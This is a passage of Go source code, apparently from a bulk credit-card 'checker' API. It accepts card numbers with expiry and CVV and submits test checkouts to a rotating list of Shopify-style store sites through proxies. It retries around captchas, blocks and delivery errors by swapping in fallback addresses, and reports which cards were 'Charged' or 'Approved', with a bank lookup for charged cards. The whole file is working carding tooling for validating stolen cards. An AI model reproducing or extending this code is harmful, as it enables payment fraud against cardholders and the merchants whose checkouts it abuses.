				code == "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE" ||
				strings.Contains(combinedLower, "delivery address") ||
				strings.Contains(combinedLower, "ship to this address") ||
				strings.Contains(combinedLower, "no delivery strategy")
			if isDeliveryAddr {
				fbCC := "US"
				if mapped, ok := deliveryFallbackCC[addr.CountryCode]; ok {
					fbCC = mapped
				}
				fbAddr := pickAddrByCountry(fbCC)
				fbsv := deepCopyMap(submitVars)
				if inp, ok := fbsv["input"].(map[string]interface{}); ok {
					if fDel, ok := inp["delivery"].(map[string]interface{}); ok {
						if fdLines, ok := fDel["deliveryLines"].([]interface{}); ok && len(fdLines) > 0 {
							if fdl, ok := fdLines[0].(map[string]interface{}); ok {
								if dest, ok := fdl["destination"].(map[string]interface{}); ok {
									if sa, ok := dest["streetAddress"].(map[string]interface{}); ok {
										sa["address1"] = fbAddr.Address1
										sa["city"] = fbAddr.City
										sa["countryCode"] = fbAddr.CountryCode
										sa["postalCode"] = fbAddr.PostalCode
										sa["zoneCode"] = fbAddr.ZoneCode
										sa["phone"] = fbAddr.Phone
									}
								}
							}
						}
					}
				}
				fbsd := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": fbsv, "operationName": "SubmitForCompletion"}
				_, fbst, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, fbsd)
				if fbst != "" {
					var fbj2 map[string]interface{}
					if json.Unmarshal([]byte(fbst), &fbj2) == nil {
						if fbr := navMap(fbj2, "data", "submitForCompletion"); fbr != nil {
							fbt := fmt.Sprintf("%v", fbr["__typename"])
							if fbt == "SubmitSuccess" || fbt == "SubmitAlreadyAccepted" || fbt == "SubmittedForCompletion" || fbt == "SubmitSuccessWithReceipt" {
								return evalRetrySubmit(fbr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
							}
						}
					}
				}
			}

			isRequiredArtifacts := code == "REQUIRED_ARTIFACTS_UNAVAILABLE"
			if isRequiredArtifacts && !requiresShipping && !triedDigital {
				physProd, physErr := fetchProductsPhysical(ourl, proxyStr)
				if physErr == nil && physProd != nil && physProd.VariantID != "" {
					return processCardFull(cc, mes, ano, cvv, siteURL, physProd, proxyStr, true)
				}
				return CheckResult{false, "No delivery available (site ships locally only)", gateway, totalPrice, currency}
			}

			if firstCode == "" {
				if code != "" {
					firstCode = code
				} else if locMsg != "" && locMsg != "<nil>" {
					firstMsg = locMsg
				}
			}
		}
		if firstCode != "" {
			return CheckResult{false, sanitizeMsg(extractCleanResponse(firstCode)), gateway, totalPrice, currency}
		}
		if firstMsg != "" {
			return CheckResult{false, sanitizeMsg(extractCleanResponse(firstMsg)), gateway, totalPrice, currency}
		}
		return CheckResult{false, sanitizeMsg(extractCleanResponse(submitText)), gateway, totalPrice, currency}

	case "Throttled":
		return CheckResult{false, "THROTTLED", gateway, totalPrice, currency}

	default:
		return CheckResult{false, extractCleanResponse(submitText), gateway, totalPrice, currency}
	}
}

func navMap(m interface{}, keys ...string) map[string]interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	for _, k := range keys {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	return cur
}

func navSlice(m interface{}, keys ...string) []interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	last := keys[len(keys)-1]
	for _, k := range keys[:len(keys)-1] {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	sl, _ := cur[last].([]interface{})
	return sl
}

func deepCopyMap(m map[string]interface{}) map[string]interface{} {
	b, _ := json.Marshal(m)
	var out map[string]interface{}
	json.Unmarshal(b, &out)
	return out
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

type CCData struct {
	CC, Mes, Ano, CVV string
}

func parseCCString(s string) (CCData, error) {
	parts := strings.Split(strings.TrimSpace(s), "|")
	if len(parts) != 4 {
		return CCData{}, fmt.Errorf("invalid CC format - use: CC|MM|YYYY|CVV")
	}
	return CCData{
		CC:  strings.TrimSpace(parts[0]),
		Mes: strings.TrimSpace(parts[1]),
		Ano: strings.TrimSpace(parts[2]),
		CVV: strings.TrimSpace(parts[3]),
	}, nil
}

var approvedResponses = map[string]bool{
	"INSUFFICIENT_FUNDS": true,
	"INCORRECT_CVC":      true,
}

func loadSites() []string {
	f, err := os.Open("sites.txt")
	if err != nil {
		log.Println("[api] WARNING: sites.txt not found")
		return nil
	}
	defer f.Close()
	var out []string
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.HasPrefix(line, "http") {
			line = "https://" + line
		}
		out = append(out, line)
	}
	return out
}

func sitesSlice() []string {
	v := sitesAtom.Load()
	if v == nil {
		return nil
	}
	return v.([]string)
}

func pickSite() string {
	s := sitesSlice()
	if len(s) == 0 {
		return ""
	}
	clean := make([]string, 0, len(s))
	for _, u := range s {
		if !isCaptchaCoolingDown(u) {
			clean = append(clean, u)
		}
	}
	if len(clean) > 0 {
		return clean[rand.Intn(len(clean))]
	}
	return s[rand.Intn(len(s))]
}

func jsonResp(w http.ResponseWriter, code int, v interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	json.NewEncoder(w).Encode(v)
}

func buildResult(ccRaw string, res CheckResult, elapsed string) map[string]string {
	priceStr := formatPositivePrice(res.Price)
	if priceStr == "" {
		priceStr = "1.00"
	}
	currStr := strings.TrimSpace(res.Currency)
	if currStr == "" || currStr == "<nil>" {
		currStr = "USD"
	}
	gateStr := res.Gateway
	if gateStr == "" {
		gateStr = "Shopify Payments"
	}
	isCharged := "False"
	isApproved := "False"
	if res.Response == "ORDER_PLACED" {
		isCharged = "True"
	} else if res.Success {
		isApproved = "True"
	}
	if approvedResponses[res.Response] {
		isApproved = "True"
	}
	displayResponse := strings.TrimSpace(res.Response)
	if displayResponse == "" {
		displayResponse = "EMPTY_RESPONSE"
	}
	return map[string]string{
		"Response":    displayResponse,
		"RawResponse": res.Response,
		"CC":          ccRaw,
		"Price":       priceStr + " " + currStr,
		"Gate":        gateStr,
		"Charged":     isCharged,
		"Approved":    isApproved,
		"Time":        elapsed,
	}
}

func handleCheck(w http.ResponseWriter, r *http.Request) {
	select {
	case workerSem <- struct{}{}:
		defer func() { <-workerSem }()
	default:
		jsonResp(w, 503, map[string]string{"error": "at capacity"})
		return
	}
	activeWorkers.Add(1)
	defer activeWorkers.Add(-1)

	rawQS := r.URL.RawQuery
	var ccRaw, proxyStr, siteOverride string
	for _, part := range strings.Split(rawQS, "&") {
		if strings.HasPrefix(part, "proxy=") {
			proxyStr, _ = url.QueryUnescape(part[len("proxy="):])
		} else if strings.HasPrefix(part, "site=") {
			siteOverride, _ = url.QueryUnescape(part[len("site="):])
			siteOverride = strings.TrimSpace(siteOverride)
		} else if ccRaw == "" {
			decoded, _ := url.QueryUnescape(part)
			decoded = strings.TrimSpace(decoded)
			if eqIdx := strings.Index(decoded, "="); eqIdx != -1 {
				pipeIdx := strings.Index(decoded, "|")
				if pipeIdx < 0 || eqIdx < pipeIdx {
					decoded = decoded[eqIdx+1:]
				}
			}
			if strings.Contains(decoded, "|") {
				ccRaw = decoded
			}
		}
	}

	if ccRaw == "" {
		jsonResp(w, 400, map[string]string{"error": "Missing CC. Use: /?CC|MM|YY|CVV&proxy=host:port:user:pass"})
		return
	}
	parsed, err := parseCCString(ccRaw)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": err.Error()})
		return
	}

	site := siteOverride
	if site != "" && !strings.HasPrefix(site, "http") {
		site = "https://" + site
	}
	if site == "" {
		site = pickSite()
	}
	if site == "" {
		jsonResp(w, 503, map[string]string{"error": "No sites loaded"})
		return
	}

	type cardResult struct {
		res  CheckResult
		site string
	}
	done := make(chan cardResult, 1)
	go func() {
		var res CheckResult
		usedSite := site
		for attempt := 0; attempt <= maxRetries; attempt++ {
			if attempt > 0 {
				if siteOverride != "" {
					break
				}
				newSite := pickSite()
				if newSite != "" && newSite != usedSite {
					usedSite = newSite
				}
			}
			res = processCard(parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, usedSite, proxyStr)
			if !isRetryableResult(res.Response) {
				break
			}
		}
		done <- cardResult{res, usedSite}
	}()

	t0 := time.Now()
	select {
	case cr := <-done:
		elapsed := fmt.Sprintf("%.1fs", time.Since(t0).Seconds())
		result := buildResult(ccRaw, cr.res, elapsed)
		if result["Charged"] == "True" {
			bin := binLookup(parsed.CC[:6])
			result["BIN"] = bin.Brand + " | " + bin.Bank
		}
		jsonResp(w, 200, result)
	case <-time.After(60 * time.Second):
		jsonResp(w, 504, map[string]string{"error": "card check timeout", "Response": "timeout", "Gate": "", "Charged": "False", "Approved": "False"})
	}
}

func isRetryableResult(resp string) bool {
	finals := []string{
		"ORDER_PLACED", "CARD_DECLINED", "INSUFFICIENT_FUNDS",
		"EXPIRED_CARD", "WRONG_CVV", "OTP_REQUIRED",
		"INVALID_CARD", "DO_NOT_HONOR", "DECLINED",
		"INCORRECT_NUMBER", "INCORRECT_CVC",
	}
	up := strings.ToUpper(resp)
	for _, f := range finals {
		if strings.Contains(up, f) {
			return false
		}
	}
	retryable := []string{
		"SITE ERROR", "CART FAILED", "CART ADD", "TLS CLIENT", "TIMEOUT",
		"THROTTLED", "REQUEST FAILED", "NO PRODUCT", "NO SITES",
		"BOT_BLOCK", "GENERIC_ERROR", "CAPTCHA_REQUIRED",
		"INVALID JSON", "EMPTY RESPONSE", "HTML BLOCK",
		"HTTP 401", "HTTP 403", "HTTP 429", "HTTP 503",
		"VAULT", "DELIVERY", "PROXY",
		"SUBMIT FAILED", "SUBMIT REJECTED", "CHANGE PROXY",
		"NOFILE", "DIAL", "CONNECTION",
		"SESSION TOKEN", "FAILED TO GET SESSION",
		"COULDN'T COMPLETE", "COULD NOT COMPLETE",
		"CHECKOUT ERROR", "CHECKOUT:",
		"RATE LIMIT", "I/O TIMEOUT",
	}
	for _, r := range retryable {
		if strings.Contains(up, r) {
			return true
		}
	}
	return false
}

func handleBatch(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonResp(w, 405, map[string]string{"error": "POST only"})
		return
	}
	proxyStr, _ := url.QueryUnescape(r.URL.Query().Get("proxy"))
	r.Body = http.MaxBytesReader(w, r.Body, 64<<20)
	body, err := io.ReadAll(r.Body)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": "body read: " + err.Error()})
		return
	}
	var ccs []string
	for _, l := range strings.Split(string(body), "\n") {
		l = strings.TrimSpace(l)
		if l != "" && !strings.HasPrefix(l, "#") {
			ccs = append(ccs, l)
		}
	}
	if len(ccs) == 0 {
		jsonResp(w, 400, map[string]string{"error": "No valid CCs in body"})
		return
	}

	w.Header().Set("Content-Type", "application/x-ndjson")
	w.Header().Set("X-Accel-Buffering", "no")
	w.WriteHeader(200)
	flusher, canFlush := w.(http.Flusher)

	concurrency := batchWorkers
	if concurrency > len(ccs) {
		concurrency = len(ccs)
	}
	pool := make(chan struct{}, concurrency)

	results := make(chan []byte, len(ccs))
	var wg sync.WaitGroup
	for _, ccRaw := range ccs {
		wg.Add(1)
		go func(ccLine string) {
			defer wg.Done()
			pool <- struct{}{}
			defer func() { <-pool }()

			parsed, err := parseCCString(ccLine)
			if err != nil {
				b, _ := json.Marshal(map[string]string{"CC": ccLine, "error": err.Error()})
				results <- b
				return
			}
			site := pickSite()
			if site == "" {
				b, _ := json.Marshal(map[string]string{"CC": ccLine, "error": "No sites"})
				results <- b
				return
			}

			t0 := time.Now()
			usedSiteBatch := site
			var res CheckResult
			for attempt := 0; attempt <= maxRetries; attempt++ {
				if attempt > 0 {
					ns := pickSite()
					if ns != "" && ns != usedSiteBatch {
						usedSiteBatch = ns
					}
				}
				res = processCard(parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, usedSiteBatch, proxyStr)
				if !isRetryableResult(res.Response) {
					break
				}
			}
			elapsed := fmt.Sprintf("%.1fs", time.Since(t0).Seconds())
			out := buildResult(ccLine, res, elapsed)
			if out["Charged"] == "True" {
				bin := binLookup(parsed.CC[:6])
				out["BIN"] = bin.Brand + " | " + bin.Bank
			}
			b, _ := json.Marshal(out)
			results <- b
		}(ccRaw)
	}
	go func() { wg.Wait(); close(results) }()
	for line := range results {
		w.Write(line)
		w.Write([]byte("\n"))
		if canFlush {
			flusher.Flush()
		}
	}
}

func handleHealth(w http.ResponseWriter, r *http.Request) {
	sc := len(sitesSlice())
	mode := "keyless_auto_skip"
	if globalCaptchaCfg.APIKey != "" {
		mode = "solver_" + globalCaptchaCfg.Provider
	}
	jsonResp(w, 200, map[string]interface{}{
		"status":                "ok",
		"sites":                 sc,
		"captcha_skipped_sites": captchaSkippedCount(),
		"captcha_mode":          mode,
		"workers_cap":           maxWorkers,
		"workers_busy":          int(activeWorkers.Load()),
	})
}

func handleStats(w http.ResponseWriter, r *http.Request) {
	sc := len(sitesSlice())
	uptimeSec := int64(time.Since(apiStartTime).Seconds())
	cores := runtime.NumCPU()

	var load1, load5, load15 float64
	if raw, err := os.ReadFile("/proc/loadavg"); err == nil {
		fmt.Sscanf(string(raw), "%f %f %f", &load1, &load5, &load15)
	}
	cpuPct := 0.0
	if cores > 0 {
		cpuPct = load1 / float64(cores) * 100
		if cpuPct > 100 {
			cpuPct = 100
		}
	}

	var ramTotalKB, ramFreeKB, ramAvailKB int64
	if raw, err := os.ReadFile("/proc/meminfo"); err == nil {
		for _, line := range strings.SplitN(string(raw), "\n", 30) {
			var key string
			var val int64
			fmt.Sscanf(line, "%s %d", &key, &val)
			switch key {
			case "MemTotal:":
				ramTotalKB = val
			case "MemFree:":
				ramFreeKB = val
			case "MemAvailable:":
				ramAvailKB = val
			}
		}
	}
	ramUsedKB := ramTotalKB - ramAvailKB
	if ramAvailKB == 0 {
		ramUsedKB = ramTotalKB - ramFreeKB
	}

	jsonResp(w, 200, map[string]interface{}{
		"cpu_pct":       math.Round(cpuPct*10) / 10,
		"cpu_cores":     cores,
		"ram_used_gb":   math.Round(float64(ramUsedKB)/1e6*100) / 100,
		"ram_total_gb":  math.Round(float64(ramTotalKB)/1e6*100) / 100,
		"ram_pct":       math.Round(float64(ramUsedKB)/float64(ramTotalKB)*1000) / 10,
		"load_1m":       math.Round(load1*100) / 100,
		"load_5m":       math.Round(load5*100) / 100,
		"load_15m":      math.Round(load15*100) / 100,
		"uptime_sec":    uptimeSec,
		"active_checks": int(activeWorkers.Load()),
		"workers_cap":   maxWorkers,
		"sites":         sc,
		"goroutines":    runtime.NumGoroutine(),
	})
}

func main() {
	raiseNofileLimit()

	if v := os.Getenv("GOMAXPROCS"); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			runtime.GOMAXPROCS(n)
		} else {
			runtime.GOMAXPROCS(runtime.NumCPU())
		}
	} else {
		runtime.GOMAXPROCS(runtime.NumCPU())
	}

	rand.Seed(time.Now().UnixNano())

	loaded := loadSites()
	sitesMu.Lock()
	sites = loaded
	sitesMu.Unlock()
	sitesAtom.Store(loaded)
	log.Printf("[api] loaded %d sites into memory cache", len(loaded))

	port := os.Getenv("PORT")
	if port == "" {
		port = "8081"
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/", handleCheck)
	mux.HandleFunc("/batch", handleBatch)
	mux.HandleFunc("/health", handleHealth)
	mux.HandleFunc("/stats", handleStats)

	srv := &http.Server{
		Addr:              "0.0.0.0:" + port,
		Handler:           mux,
		ReadHeaderTimeout: 5 * time.Second,
		ReadTimeout:       90 * time.Second,
		WriteTimeout:      0,
		IdleTimeout:       300 * time.Second,
		MaxHeaderBytes:    1 << 20,
	}

	log.Printf("[api] listening on :%s | workers=%d batch_concurrency=%d pci_sem=%d cpus=%d",
		port, maxWorkers, batchWorkers, cap(pciSemaphore), runtime.NumCPU())
	if err := srv.ListenAndServe(); err != nil {
		log.Fatal(err)
	}
}
